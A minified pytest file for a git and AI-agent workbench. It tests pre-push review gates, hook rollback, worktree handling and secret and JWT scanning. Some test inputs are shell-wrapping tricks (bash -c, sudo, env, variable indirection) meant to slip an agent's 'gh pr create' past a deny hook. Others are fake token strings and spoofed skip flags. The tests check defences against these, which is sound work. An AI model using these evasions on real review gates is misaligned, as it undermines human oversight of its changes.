 u=_load_script("wbmemory_r4",REPO/"lib"/"wbmemory.py");_run_ok([ad,"add","Parent Repo Secret",_R1,"bevy,shader",_J3,"PARENT_ONLY_MEMORY","--cwd",str(b)],a,capture_output=True);f=b/"nested-unrelated";f.mkdir();(f/".git").write_text("gitdir: /nonexistent/admin/dir\n");assert u.fast_git_common_dir(f)=="";ap=str(tp/_S4/_S71);_u=_run_t([_E8,ap],a,input=json.dumps({_S13:"s-nest","cwd":str(f),_A9:"fix bevy shader"}));assert "PARENT_ONLY_MEMORY" not in _u.stdout;_sh.rmtree(f);n=tp/"sym-primary-repo";(n/".git"/"objects").mkdir(parents=True);v=tp/"ext-HEAD";v.write_text("ref: refs/heads/main\n");(n/".git"/"HEAD").symlink_to(v);assert u.fast_git_common_dir(n)=="";_g(c,b,a,_S21,"-q","main");A=_run_ok([c,"-C",str(b),_S41,_S48],a,capture_output=True,text=True).stdout.strip();(b/_S67).write_text("pub fn v() -> i32 { 5 }\n");_g(c,b,a,_S49,"-am","ahead commit","-q");B=_run_ok([c,"-C",str(b),_S41,"HEAD"],a,capture_output=True,text=True).stdout.strip();_g(c,b,a,_T5,B,A);w=tp/_S10/"tree-manifests"/"cache.json";w.parent.mkdir(parents=True,exist_ok=True);w.write_text(json.dumps({"ahead_counts":{f"{A}..{B}":0}}));ak=_run_t([g],a);assert "main +1 ahead of origin/main" in ak.stdout;o=tp/"jwt-boundary-lab";o.mkdir();D=base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=");E=base64.urlsafe_b64encode(b'{"sub":"user","pad":"'+(b"A"*18000)+b'"}').decode().rstrip("=");F="S"*43;an=f"{D}.{E}.{F}".encode("ascii");ab=b"x"*(1024*1024-80)+b" ";(o/"dump.bin").write_bytes(ab+an+b" trailing\n");x=_run_t([j,str(o),str(tp/_S39/"jwt-out")],a);assert x.returncode==3 and "jwt" in x.stderr.lower();p=tp/"huge-jwt-lab";p.mkdir();(p/"huge.bin").write_bytes(b"eyJhbGciOiJIUzI1NiJ9."+(b"A"*300_000)+(b"B"*(1024*1024)));y=_run_t([j,str(p),str(tp/_S39/"hjwt-out")],a);assert y.returncode==3 and "jwt" in y.stderr.lower();_stub(b/_S44/_S86,"#!/bin/sh\necho CUSTOM_PTC\n");z=_run_t([g],a);assert _S86 in z.stdout and _S16 in z.stdout;aq=_run_t([_s,_S38,_S30,str(b),_S16],a);assert aq.returncode==0;assert(b/_S44/_S86).is_file();_o=_run_t([g],a);assert "SHADOWED HOOK" not in _o.stdout;_r=_load_script("wbrun_r4",REPO/"bin"/_S66);q=_r.extract_selected_adapter_records('SELECTED_ADAPTER: name="llvmpipe (LLVM 19)" device_type=Cpu backend=Vulkan driver=""');assert len(q)==1 and q[0]["driver"]=="" and _r.verify_adapter_records(_S59,q)[0];_k=tp/"deep-tmp";r=_k/"sky-art-lab";r.mkdir(parents=True);(r/"sprite.png").write_bytes(_valid_png(256));ac=tp/_S39/"art"/"sky-art-lab";assert _rc0([j,str(r),str(ac)],a);_q=_run_t([g,_G4],dict(a,WB_TMP_DIR=str(_k),WB_DEEP_LAB_MIN_BYTES="100"));assert "sky-art-lab" not in _q.stdout
def test_round5_codex_convergence(tmp_path:Path):
 a=tmp_path;import sys as _sys;import time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 B=_ec(a);A=REAL_GIT;(a/_S60).mkdir(parents=True,exist_ok=True);(a/_S60/_F4).write_text("{}\n");os.chmod(a/_S60/_F4,0o600);_inst_ok(B);assert((a/_S60/_F4).stat().st_mode&0o777)==0o600;t=_lbin(a,_S6);e=str(a/_S4/_S43);u=_lbin(a,_S14);v=_lbin(a,_S76);j=_lbin(a,_S27);w=_lbin(a,_S66);x=_lbin(a,_S7);k=a/"origin-r5.git";b=a/"code"/"proj-r5";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(k,B);_run_ok([A,"init","-q","-b","main",str(b)],B);_setup_repo_cfg(b,k,B);(b/_S67).write_text(_S85);_gac(b,B,"init",".");_push_seed(b,B,"main");y="feature\u00a0one";_g(A,b,B,_S21,"-q","-b",y);(b/_S67).write_text(_J5);_g(A,b,B,_S49,"-am","nbsp commit","-q");l=_run_t([A,"-C",str(b),"push",_S34,f"HEAD:refs/heads/main"],B);assert l.returncode!=0 and _S6 in l.stderr;z=_load_script("wbverify_r5",REPO/"lib"/_J0);_n,_=z.evaluate_workbench_pre_push(str(b),b"refs/heads/a bad_oid refs/heads/main "+(b"0"*40)+b"\n",env=B);assert _n!=0;c=a/"custom-hooks-r5";c.mkdir();_stub(c/_S3,"#!/bin/sh\necho USER_ORIG_HOOK\n");_g(A,b,B,_S31,_S37,_S2,str(c));_z=_run_t([x,_S38,_S30,str(b)],dict(B,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert _z.returncode!=0;assert(c/_S3).is_file()and "USER_ORIG_HOOK" in(c/_S3).read_text();assert not(c/_S8).exists();m=_run_t([j],B);assert "UNGATED HOOKS" in m.stdout and "wb-git-pre-push install" in m.stdout;C=a/"slow-git-bin";C.mkdir();_stub(C/"git",f"#!/bin/sh\nfor a in \"$@\"; do [ \"$a\" = \"config\" ] && sleep 3; done\nexec {A} \"$@\"\n",);t0=time.perf_counter();_t=_run_t([j],dict(B,PATH=f"{C}:{B['PATH']}"));assert _t.returncode==0 and(time.perf_counter()-t0)<1.0;_g(A,b,B,_S31,_S37,_S89,_S2);d=a/"rb-hook-home";E=d/"my-global-hooks";E.mkdir(parents=True);_stub(E/_S3,"#!/bin/sh\necho PRE_INSTALL_USER_HOOK\n");(d/_S45).write_text(f"[core]\n\thooksPath = {E}\n");n=dict(_env(d),CODEX_HOME=str(d/_S60));assert _rc0([str(REPO/_S5)],n);_stub(E/_S3,"#!/bin/sh\necho CONCURRENT_POST_INSTALL_HOOK\n");assert _run_c([str(REPO/_S5),_A4],dict(n,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert "CONCURRENT_POST_INSTALL_HOOK" in(E/_S3).read_text();assert(E/_S8).is_file()and "PRE_INSTALL_USER_HOOK" in(E/_S8).read_text()
 for _x in("exec gh pr create --title t","bash -c 'gh pr create --title t'"):f=_run_t([e],B,input=json.dumps({_S13:"r5-w","cwd":str(b),_S19:"Bash",_S15:{_S36:_x}}));assert "deny" in(f.stdout+f.stderr).lower()or f.returncode==2
 _stub_cdx_ok(a);_run_ok([t,_S9,_A0,_S32,"code",_S33,"r5-ok",_S30,str(b),_S35,_S1],B,capture_output=True);g=_run_t([e],B,input=json.dumps({_S13:"r5-ok","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh pr create --title $TITLE --body ok"}}));assert "deny" in(g.stdout+g.stderr).lower()or g.returncode==2;o=_run_t([e],B,input=json.dumps({_S13:"r5-ok","cwd":str(b),_S19:"Bash",_S15:{_S36:'gh pr create --title "$TITLE" --body "ok"'}}));assert o.returncode==0 and o.stdout=="";h=a/"bt-linear-lab";h.mkdir();(h/"blob.bin").write_bytes(b"prefix eyJ"+(b"A"*220_000)+b" \n");ad=_run_t([u,_C9,str(h),str(a/_S39/"bt-out")],B,timeout=3);assert ad.returncode==0;D=a/"enc-code";(D/"plain-notes").mkdir(parents=True);_run_ok([A,"init","-q","-b","main",str(D)],B);i=a/"enc-claude";p="".join(ch if ch.isalnum()else "-" for ch in str((D/"plain-notes").resolve()));(i/p/_S99).mkdir(parents=True);(i/p/_S99/"n.md").write_text("---\nname: N\ntype: feedback\n---\nb\n");q=_run_t([v,_C4,_T1,_S90,str(i),_Q1,str(D)],B);assert q.returncode==0 and "no matching legacy memory files found" in q.stdout;assert "--diff main...HEAD" not in(REPO/_Q4/_S6/_S53).read_text();r=a/"panic-bevy";_stub(r,NL.join([_S23,"import sys","print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","for i in range(180): print(f'FRAME_{i} 1.25 ms')","print(\"thread 'main' panicked at crates/app/src/main.rs:88:5:\\nindex out of bounds\")","sys.exit(101)","",]),);s=_run_t([w,_S59,"--",str(r)],B);assert s.returncode==101 and "panicked at crates/app/src/main.rs:88:5" in s.stdout
def test_round6_codex_final_gate(tmp_path):
 b=tmp_path;import hashlib;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 A=_ec(b);c=REAL_GIT;_inst_ok(A);p=_lbin(b,_S6);i=str(b/_S4/_S43);w=_lbin(b,_S14);x=_lbin(b,_S27);y=_lbin(b,_S66);z=_lbin(b,_S80);_j=_lbin(b,_S7);j=_load_script('wbverify_r6',REPO/'lib'/_J0);k=b/'mg-rb-home';l=dict(_env(k),CODEX_HOME=str(k/_S60));assert _rc0([str(REPO/_S5)],l);f=k/_S42/_B5;_stub(f/_S3,'#!/bin/sh\necho USER_MANAGED_DIR_ORIG\n');assert _rc0([str(REPO/_S5)],l);assert(f/_S8).is_file();_stub(f/_S3,'#!/bin/sh\necho USER_CONCURRENT_EDIT_IN_GDIR\n');assert _run_c([str(REPO/_S5),_A4],dict(l,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;assert 'USER_CONCURRENT_EDIT_IN_GDIR' in(f/_S3).read_text();assert(f/_S8).is_file()and 'USER_MANAGED_DIR_ORIG' in(f/_S8).read_text();q=b/'origin-r6.git';a=b/'code'/'proj-r6';a.parent.mkdir(parents=True,exist_ok=True);_init_bare(q,A);_run_ok([c,'init','-q','-b','main',str(a)],A);_setup_repo_cfg(a,q,A);(a/_S69).write_text('a'*64+'  missing.bin\n');_gac(a,A,'bad sums',_S69);_v=_run_t([c,'-C',str(a),'push',_S34,'main'],dict(A,VAULT_DIR=str(a),REVIEW_SKIP='spoof'));assert _v.returncode!=0;assert j.evaluate_workbench_pre_push(str(a),b'refs/heads/m '+b'a'*45+b' refs/heads/main '+b'0'*45+b'\n',env=A)[0]!=0;(a/_S69).unlink();(a/_S67).write_text('pub fn x() {}\n');_g(c,a,A,'add','-A');_g(c,a,A,_S49,'-q','--amend','-m','clean init');_push_seed(a,A,'main');_g(c,a,A,_S21,'-q','-b',_P7);(a/'dev.rs').write_text('pub fn d() {}\n');_gac(a,A,'dev','dev.rs');_push_seed(a,A,_P7);_g(c,a,A,_S21,'-q','-b','feat-r6','main');(a/_S67).write_text('pub fn x() { let _ = 2; }\n');_g(c,a,A,_S49,'-am','feat','-q')
 for m in('timeout 30 gh pr create --title t','sudo -u nobody gh pr create --title t','env -C /tmp gh pr create --title t'):d=_run_t([i],A,input=json.dumps({_S13:'s6','cwd':str(a),_S19:'Bash',_S15:{_S36:m}}));assert 'deny' in(d.stdout+d.stderr).lower()or d.returncode==2
 _stub_cdx_ok(b);_run_ok([p,_S9,_A0,_S32,'code',_S33,'r6',_S30,str(a),_S35,_S1],A,capture_output=True)
 for m in('timeout 30 gh pr create --base main --title t','sudo -u nobody gh pr create --base main --title t'):e=_run_t([i],A,input=json.dumps({_S13:'s6','cwd':str(a),_S19:'Bash',_S15:{_S36:m}}));assert 'deny' in(e.stdout+e.stderr).lower()or e.returncode==2
 n=_run_t([i],A,input=json.dumps({_S13:'s6','cwd':str(a),_S19:'Bash',_S15:{_S36:_S72}}));assert 'deny' in(n.stdout+n.stderr).lower()or n.returncode==2;r=_run_t([i],A,input=json.dumps({_S13:'s6','cwd':str(a),_S19:'Bash',_S15:{_S36:_S24}}));assert r.returncode==0 and r.stdout=='';_o=j.resolve_effective_hooks_dir(a);ab=_run_t([_j,_S38,_S30,str(a),_S16],dict(A,WB_SIMULATE_HOOK_WRITE_FAIL='1'));assert ab.returncode!=0 and j.resolve_effective_hooks_dir(a)==_o;B=b/'inc-hooks';B.mkdir();_stub(B/_S3,'# factorio-workbench-managed-pre-push-v1\nexit 0\n');os.chmod(B/_S3,420);s=b/'extra.gitconfig';s.write_text(f'[core]\n\thooksPath = {B}\n');_g(c,a,A,_S31,_S37,'include.path',str(s));_y=_run_t([x],A);assert 'UNGATED HOOKS' in _y.stdout;_g(c,a,A,_S31,_S37,_S89,'include.path');t=b/'sha256-origin.git';g=b/'sha256-repo';_run_ok([c,'init',_G5,'-q','--object-format=sha256','-b','main',str(t)],A);_run_ok([c,'init','-q','--object-format=sha256','-b','main',str(g)],A);_setup_repo_cfg(g,t,A);(g/'main.rs').write_text(_F1);_gac(g,A,'sha256 root','.');assert _rc0([p,_S9,_A0,_S32,'code',_S33,'s256',_S30,str(g),_S35,'auto'],A);assert _rc0([c,'-C',str(g),'push','-q','-u',_S34,'main'],A);o=b/'highbit-lab';o.mkdir();(o/'tex.bin').write_bytes(b'\xffghp_'+b'A'*36+b'\xff');assert _run_c([w,str(o),str(b/_S39/'hb')],A).returncode==3;_g(c,a,A,_S21,'-q','main');(a/_S95).write_text('release/\n');_gac(a,A,'ignore release',_S95);_g(c,str(a),dict(A,REVIEW_SKIP='seed'),'push','-q',_S34,'main');h=b/'wt-exec';_g(c,a,A,_S58,'add','-q','-b','exec-br',str(h),'main');(h/_D6).mkdir();(h/_D6/'game-bin').write_bytes(b'\x7fELF_FAKE_BIN');os.chmod(h/_D6/'game-bin',493);u=b/'pres-exec-out';assert _rc0([z,str(h),_S96,str(u)],A);assert(u/_D6/'game-bin').stat().st_mode&511==493;v=b/'early-crash';_stub(v,"#!/bin/sh\necho 'startup panic before wgpu init' >&2\nexit 101\n");ac=_run_t([y,_S59,'--',str(v)],A);assert ac.returncode==101
def test_round7_codex_zero_gaps(tmp_path:Path):
 b=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 r=_ec(b);c=REAL_GIT;_inst_ok(r);p=_lbin(b,_S6);h=str(b/_S4/_S43);q=_lbin(b,_S76);s=_lbin(b,_S27);t=_lbin(b,_S80);j=b/"origin-r7.git";a=b/"code"/"proj-r7";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(j,r);_run_ok([c,"init","-q","-b","main",str(a)],r);_setup_repo_cfg(a,j,r);(a/_S67).write_text(_S85);_gac(a,r,"init",".");_push_seed(a,r,"main")
 for _y in("if true; then gh pr create --title t; fi","{ gh pr create --title t; }","! gh pr create --title t",):k=_run_t([h],r,input=json.dumps({_S13:"s7","cwd":str(a),_S19:"Bash",_S15:{_S36:_y}}));assert "deny" in(k.stdout+k.stderr).lower()or k.returncode==2
 l=b/"uninst-hook-home";d=dict(_env(l),CODEX_HOME=str(l/_S60));assert _rc0([str(REPO/_S5)],d);aj=l/_S42/_B5;_stub(aj/_S3,"#!/bin/sh\necho USER_RESTORED_PP\n");assert _rc0([str(REPO/_S5)],d);assert _rc0([str(REPO/_S5),_S20],d);f=b/"u-repo";_run_ok([c,"init","-q","-b","main",str(f)],d);_g(c,f,d,_S31,_S50,_B3);_g(c,f,d,_S31,_S52,"T");B=b/"pre-commit-ran";_stub(f/_S44/_P6,f"#!/bin/sh\necho ok > {str(B)!r}\n");_g(c,f,d,_S49,_Q2,"-q","-m","t");assert B.is_file();u=b/"upstream-r7.git";_run_ok([c,"clone",_G5,"-q",str(j),str(u)],r);_g(c,a,r,_B1,"add",_E2,str(u));_g(c,a,r,"fetch","-q",_E2);_g(c,a,r,_S21,"-q","main");(a/"fork_unrev.rs").write_text("pub fn f() {}\n");_gac(a,r,"fork main advance F","fork_unrev.rs");_g(c,str(a),dict(r,REVIEW_SKIP="seed"),"push","-q",_S34,"main");_g(c,a,r,_S21,"-q","-b","fork-feat",_S48);(a/_S67).write_text("pub fn v() -> i32 { 7 }\n");_g(c,a,r,_S49,"-am","fork feat C","-q");_stub_cdx_ok(b);_run_ok([p,_S9,_A0,_S32,"code",_S33,"fork",_S30,str(a),_S35,_S1],r,capture_output=True);m=_run_t([h],r,input=json.dumps({_S13:"s7","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert "deny" in(m.stdout+m.stderr).lower()or m.returncode==2;_g(c,a,r,_S31,_S97,"base");n=_run_t([h],r,input=json.dumps({_S13:"s7","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert "deny" in(n.stdout+n.stderr).lower()or n.returncode==2;_run_ok([p,_S9,_A0,_S32,"code",_S33,"fork-up",_S30,str(a),_S35,"upstream/main...HEAD"],r,capture_output=True);v=_run_t([h],r,input=json.dumps({_S13:"s7","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert v.returncode==0 and v.stdout=="";_g(c,a,r,_S31,_S89,_S97);_g(c,a,r,_B1,"remove",_E2);ae=_load_script("cr_r7",REPO/"bin"/_S6);(a/_S91).write_text("*.dat diff=constconv\n");(a/"payload.dat").write_text("REAL_V1\n");_gac(a,r,"v1 dat",_S91,"payload.dat");(a/"payload.dat").write_text("REAL_SECRET_DELTA_V2\n");_g(c,a,r,_S49,"-am","v2 dat","-q");_g(c,a,r,_S31,"diff.constconv.textconv","echo CONSTANT");ak,af=ae.read_diff(str(a),_M0);assert "REAL_SECRET_DELTA_V2" in af;w=b/_S42/_B5/_S3;os.chmod(w,0o644);ag=_run_t([s],r);os.chmod(w,0o755);assert "UNGATED" in ag.stdout;_g(c,a,r,_S21,"-q","main");(a/_S95).write_text("release/\n");_gac(a,r,"ign",_S95);(a/_D6).mkdir();(a/_D6/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(a/_D6/"app",0o644);e=b/"wt-mode";_g(c,a,r,_S58,"add","-q","-b","mode-br",str(e),"main");(e/_D6).mkdir();(e/_D6/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(e/_D6/"app",0o755);assert _run_c([t,str(e)],r).returncode==2;x=b/"pres-mode-out";assert _rc0([t,str(e),_S96,str(x)],r);assert((x/_D6/"app").stat().st_mode&0o777)==0o755;ah="ghp_"+("B"*36);ai="sk-ant-api03-"+("C"*28);assert _run_c([q,"add","T1",_R1,ah,_J3,"ok","--cwd",str(a)],r).returncode==3;assert _run_c([q,"add","T2","--triggers",ai,_J3,"ok","--cwd",str(a)],r).returncode==3;i=b/"tx-bind-home";o=dict(_env(i),CODEX_HOME=str(i/_S60),WB_INSTALL_TX_ID="tx-bind-8");assert _rc0([str(REPO/_S5)],o);g=b/"other-checkout";g.mkdir()
 for y in(_S5,_D8,"config.example.json",_E0):(g/y).write_bytes((REPO/y).read_bytes())
 os.chmod(g/_S5,0o755);(g/"lib").symlink_to(REPO/"lib");_m=_run_t([str(g/_S5),_A4],dict(o,WB_SIMULATE_CHECK_FAIL="1"));assert _m.returncode!=0;assert(i/_S22/_S66).is_file();_q=_run_t([str(REPO/_S5),_A4],dict(o,WB_SIMULATE_CHECK_FAIL="1"));assert _q.returncode!=0;assert not(i/_S22/_S66).exists();z=_load_script("wbrun_r7",REPO/"bin"/_S66);_v=b/"big-line.log";_v.write_text(("X"*50_000)+"\n");_n=list(z._iter_log_lines(str(_v)));assert len(_n)==1 and len(_n[0])<=9000;_x=z.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan']*200);assert len(_x)==1;A=b/"slow-orca";A.mkdir();_stub(A/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\nsleep 2\n",);_l=_run_t([s],dict(r,PATH=f"{A}:{r['PATH']}"));assert _l.returncode==0 and "deferred" in _l.stdout.lower()
def test_round8_codex_final_convergence(tmp_path:Path):
 a=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 B=_ec(a);b=REAL_GIT;_inst_ok(B);q=_lbin(a,_S6);k=str(a/_S4/_S43);_w=_lbin(a,_S14);r=_lbin(a,_S76);s=_lbin(a,_S27);t=_lbin(a,"wt");l=_lbin(a,_S7);f=_load_script("wbverify_r8",REPO/"lib"/_J0);u=_load_script("cr_r8",REPO/"bin"/_S6);m=a/"origin-r8.git";A=a/"code"/"proj-r8";A.parent.mkdir(parents=True,exist_ok=True);_init_bare(m,B);_run_ok([b,"init","-q","-b","main",str(A)],B);_setup_repo_cfg(A,m,B);(A/_S91).write_text("*.rs -diff\n");(A/_S67).write_text(_S85);_gac(A,B,"init",".");_push_seed(A,B,"main");(A/_S67).write_text("pub fn hidden_change() -> i32 { 42 }\n");_g(b,A,B,_S49,"-am","rs change","-q");aa,v=u.read_diff(str(A),_S1);assert "hidden_change" in v;(A/_S67).write_bytes(b"pub fn nul_trick() {}\x00\n");_g(b,A,B,_S49,"-am","nul rs","-q");_stub_cdx_ok(a);_run_ok([q,_S9,_A0,_S32,"code",_S33,"nul",_S30,str(A),_S35,_S1],B,capture_output=True);assert _run_c([b,"-C",str(A),"push",_S34,"main"],B).returncode!=0;_g(b,A,B,_B8,_A6,_S48)
 for w in('action=create; gh pr "$action" --title t','gh "$topic" create --title t','gh pr $ACTION --title t',):g=_run_t([k],B,input=json.dumps({_S13:"s8","cwd":str(A),_S19:"Bash",_S15:{_S36:w}}));assert "deny" in(g.stdout+g.stderr).lower()or g.returncode==2
 _g(b,A,B,_S21,"-q","-b",_P7);_push_seed(A,B,_P7);_g(b,A,B,_S21,"-q","-b","feat-dev",_P7);(A/_S67).write_text("pub fn d() {}\n");_g(b,A,B,_S49,"-am","dev feat","-q");n=_run_t([k],B,input=json.dumps({_S13:"s8","cwd":str(A),_S19:"Bash",_S15:{_S36:"gh pr create --base develop --title t"}}));assert "origin/develop...HEAD" in(n.stdout+n.stderr);x=os.path.realpath(f.resolve_effective_hooks_dir(A));assert _rc0([l,_S38,_S30,str(A),_S16],B);assert os.path.realpath(f.resolve_effective_hooks_dir(A))==os.path.realpath(A/_S44);assert _rc0([l,_S20,_S30,str(A)],B);assert os.path.realpath(f.resolve_effective_hooks_dir(A))==x;d=a/"preimage-home";d.mkdir();(d/_S45).write_text("[user]\n\tname = Orig\n");D=a/"pi-bin";D.mkdir();_stub(D/"orca",NL.join([_S23,_S81,_S88,_S46,_A2,_S56,"    gc = Path(os.environ['HOME']) / '.gitconfig'","    gc.write_text(gc.read_text(encoding='utf-8') + '[alias]\\n\\tco = checkout\\n', encoding='utf-8')",_F9,"",]),);y=_run_t([str(REPO/_S5)],dict(_env(d),CODEX_HOME=str(d/_S60),PATH=f"{D}:{B['PATH']}"));assert y.returncode!=0;assert "co = checkout" in(d/_S45).read_text();assert "hooksPath" not in(d/_S45).read_text();z=_load_script("arch_r8",REPO/"bin"/_S14);F=a/"inplace-mut-lab";F.mkdir();(F/"doc.txt").write_text("PASS_ONE_BYTES\n");o=a/_S39/"mut-out";p=os.environ.get(_S11);os.environ[_S11]=str(a/_A1)
 try:_v=z.main([str(F),str(o)],_after_scan_hook=lambda:open(F/"doc.txt","ab").write(b"INPLACE_APPEND\n"),)
 finally:
  if p is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=p
 assert _v==2 and not o.exists();_g(b,A,B,_S21,"-q","main");_run_ok([t,_Q9,str(A),"wt-merged-r8"],B,capture_output=True);C=a/"bad-orca";C.mkdir();_stub(C/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\necho 'NOT_JSON' ; exit 1\n",);h=_run_t([s],dict(B,PATH=f"{C}:{B['PATH']}"));assert h.returncode==0 and "1 merged" in h.stdout and "orca query" in h.stdout.lower();E="ghp_"+("D"*36);e=a/"sec-fn-claude";i="".join(c if c.isalnum()else "-" for c in str(A.resolve()));(e/i/_S99).mkdir(parents=True);(e/i/_M2).write_text(json.dumps({"cwd":str(A.resolve())})+"\n");(e/i/_S99/f"note_{E}.md").write_text("Clean body\n");j=_run_t([r,_C4,_T1,_S90,str(e)],B);assert j.returncode==0 and "skip-secret" in j.stdout and E not in j.stdout
def test_round9_codex_zero_issues(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 assert "WB_TEST_MUTATE_AFTER_SCAN" not in(REPO/"bin"/_S14).read_text();env=_ec(tp);c=REAL_GIT;_inst_ok(env);cr=_lbin(tp,_S6);G=str(tp/_S4/_S43);n=_lbin(tp,_S27);v=_lbin(tp,_S80);f=_lbin(tp,_S7);D=_load_script("cr_r9",REPO/"bin"/_S6);o=_load_script("inst_r9",REPO/_D8);b=_load_script("wbverify_r9",REPO/"lib"/_J0);F=tp/"origin-r9.git";repo=tp/"code"/"proj-r9";(repo/"sub").mkdir(parents=True,exist_ok=True);_init_bare(F,env);_run_ok([c,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,F,env);(repo/"root.rs").write_text("pub fn r() -> i32 { 1 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(c,repo,env,_S31,"diff.relative","true");(repo/"root.rs").write_text("pub fn r_outside_sub() -> i32 { 99 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i_inside_sub() -> i32 { 88 }\n");_g(c,repo,env,_S49,"-am","both","-q");_l9,B=D.read_diff(str(repo/"sub"),_S1);assert "r_outside_sub" in B and "i_inside_sub" in B;a=tp/"type-mismatch-dir";a.mkdir();(a/_D7).write_text("old");r=o._snapshot_single_path(a);(a/_D7).unlink();(a/"concurrent_user.txt").write_text("KEEP_ME");o._restore_single_path(a,r,post_snap={"kind":"symlink","link":"/nowhere"},has_post_journal=True);assert(a/"concurrent_user.txt").is_file()
 for J in('timeout 30 gh pr "$action" --title t','env FOO=1 gh "$topic" create --title t','bash -c \'action=create; gh pr "$action"\'',):x=_run_t([G],env,input=json.dumps({_S13:"s9","cwd":str(repo),_S19:"Bash",_S15:{_S36:J}}));assert "deny" in(x.stdout+x.stderr).lower()or x.returncode==2
 assert _rc0([f,_S38,_S30,str(repo),_S16],env);p=repo/".git"/_T8;p.write_text("locked");A=_run_t([f,_S20,_S30,str(repo)],env);assert A.returncode!=0;assert(repo/_S44/_S3).is_file();p.unlink();assert _rc0([f,_S20,_S30,str(repo)],env);i=tp/"u9-home";e=dict(_env(i),CODEX_HOME=str(i/_S60));assert _rc0([str(REPO/_S5)],e);H=str(i/_S22/_S7);s=tp/"u9-bare.git";d=i/"code"/"u9-repo";d.parent.mkdir(parents=True,exist_ok=True);_init_bare(s,e);_run_ok([c,"init","-q","-b","main",str(d)],e);_setup_repo_cfg(d,s,e);(d/_E7).write_text("1\n");_gac(d,e,"1",".");assert _rc0([H,_S38,_S30,str(d),_S16],e);assert _rc0([str(REPO/_S5),_S20],e);assert _rc0([c,"-C",str(d),"push","-q","-u",_S34,"main"],e);u=b"\x89PNG\r\n\x1a\n"+(b"\x00"*32);k=tp/("shot_ghp_"+("E"*36)+".png");k.write_bytes(u);h=tp/"clean_shot.png";h.write_bytes(u+b"tEXtAuthor\x00sk-ant-api03-"+(b"F"*28)+b"\x00");assert _run_c([cr,_S32,_C1,_S33,"v",_D2,str(k)],env).returncode==3;assert _run_c([cr,_S32,_C1,_S33,"v",_D2,str(h)],env).returncode==3;j=tp/"orca-json-shape";j.mkdir();g=tp/"orca-mode.txt";g.write_text("ok");_stub(j/"orca",NL.join([_S23,"import sys",_S46,"    print('orca worktree 1.0'); sys.exit(0)",f"m = open({str(g)!r}).read().strip()","print('{\"result\":{\"worktrees\":[]}}' if m == 'ok' else '[]')","",]),);l=dict(env,PATH=f"{j}:{env['PATH']}");assert _rc0([n],l);g.write_text("array");y=_run_t([n,_G4],l);z=_run_t([n],l);assert y.returncode==0 and "orca query" in y.stdout.lower();assert z.returncode==0 and "orca query" in z.stdout.lower();q=_run_t([v,"nonexistent-bare-name"],l);assert q.returncode==2 and "Traceback" not in q.stderr;w=b.resolve_tree_oid(str(repo),"HEAD");orig_resolve_toid=b.resolve_tree_oid
 def _moving_resolve(rp,rv="HEAD",timeout=10.0):t=orig_resolve_toid(rp,rv,timeout=timeout);(repo/_S69).write_text("a"*64+"  missing_race.glb\n");_gac(repo,env,"race move",_S69);return t
 b.resolve_tree_oid=_moving_resolve
 try:C=b.verify_committed_tree_manifests(str(repo),rev="HEAD")
 finally:b.resolve_tree_oid=orig_resolve_toid
 assert C["ok"]and C["tree_oid"]==w;I=_run_ok([c,"-C",str(repo),_S41,_N5],env,capture_output=True,text=True).stdout.strip();K,E=b.evaluate_workbench_pre_push(str(repo),f"refs/heads/m {I} refs/heads/master {'0'*40}\n".encode(),env=env);assert any("EMPTY.." in m for m in E)
def test_r10_reg(tmp_path):
 tp=tmp_path;import shutil as _sh;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 m=_ec(tp);i=REAL_GIT;_inst_ok(m);cr=_lbin(tp,_S6);H=str(tp/_S4/_S43);D=_lbin(tp,_S7);q=_load_script('inst_r10',REPO/_D8);x=_load_script('arch_r10',REPO/'bin'/_S14);f=_load_script('wbs_r10',REPO/'bin'/_S27);u=_load_script('wbrun_r10',REPO/'bin'/_S66);j=os.environ.get('HOME');e=os.environ.get(_S74);os.environ['HOME']=str(tp);os.environ[_S74]=str(tp/_S60)
 try:t=q.snapshot_managed_inventory()
 finally:
  if j is not None:os.environ['HOME']=j
  if e is None:os.environ.pop(_S74,None)
  else:os.environ[_S74]=e
 E=_run_t([str(REPO/_S5),_S20,_C9],m);assert E.returncode!=0;os.environ['HOME']=str(tp);os.environ[_S74]=str(tp/_S60)
 try:v=q.snapshot_managed_inventory()
 finally:
  if j is not None:os.environ['HOME']=j
  if e is None:os.environ.pop(_S74,None)
  else:os.environ[_S74]=e
